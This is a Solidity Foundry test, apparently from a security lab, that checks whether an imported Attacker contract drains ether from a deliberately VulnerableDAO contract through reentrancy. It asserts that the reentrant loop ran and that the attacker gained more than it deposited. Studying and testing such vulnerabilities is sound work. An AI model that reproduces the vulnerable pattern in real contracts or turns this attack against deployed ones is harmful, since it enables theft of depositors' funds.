// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../contracts/VulnerableDAO.sol";
import "../contracts/Attacker.sol";

contract VulnerableDAOTest is Test {
    VulnerableDAO dao;
    Attacker attacker;

    function setUp() public {
        dao = new VulnerableDAO();
    }

    function test_reentrancy_drains_funds() public {
        // seed DAO with some ether from an honest user
        address depositor = address(0xBEEF);
        vm.deal(depositor, 10 ether);
        vm.prank(depositor);
        (bool ok, ) = address(dao).call{value: 5 ether}(abi.encodeWithSignature("donate()"));
        require(ok, "donate failed");

        // check DAO balance
        assertEq(address(dao).balance, 5 ether);

        // deploy attacker and call `attack()` from an EOA
        attacker = new Attacker(address(dao));
        address caller = address(0xCAFE);
        vm.deal(caller, 1 ether);

        // deposit 1 ETH into DAO under attacker contract
        vm.prank(caller);
        (bool okDep, ) = address(attacker).call{value: 1 ether}(abi.encodeWithSignature("depositToDAO()"));
        require(okDep, "depositToDAO failed");

        // start the withdraw from the attacker contract which will reenter
        vm.prank(caller);
        (bool okTrig, ) = address(attacker).call(abi.encodeWithSignature("triggerWithdraw()"));
        require(okTrig, "triggerWithdraw failed");

        // after the attack the attacker contract should have drained >1 ether (reentrancy)
        uint256 attackerBalance = address(attacker).balance;
        uint256 reentrancyRuns = attacker.reentrancyCount();
        emit log_named_uint("attacker contract balance after attack (wei)", attackerBalance);
        emit log_named_uint("attacker.reentrancyCount", reentrancyRuns);

        // Expect at least one reentrancy loop
        assertTrue(reentrancyRuns > 0, "no reentrancy occurred");
        // and the attacker should have increased its balance beyond the seed
        assertTrue(attackerBalance > 1 ether, "attacker did not gain funds");
    }
}
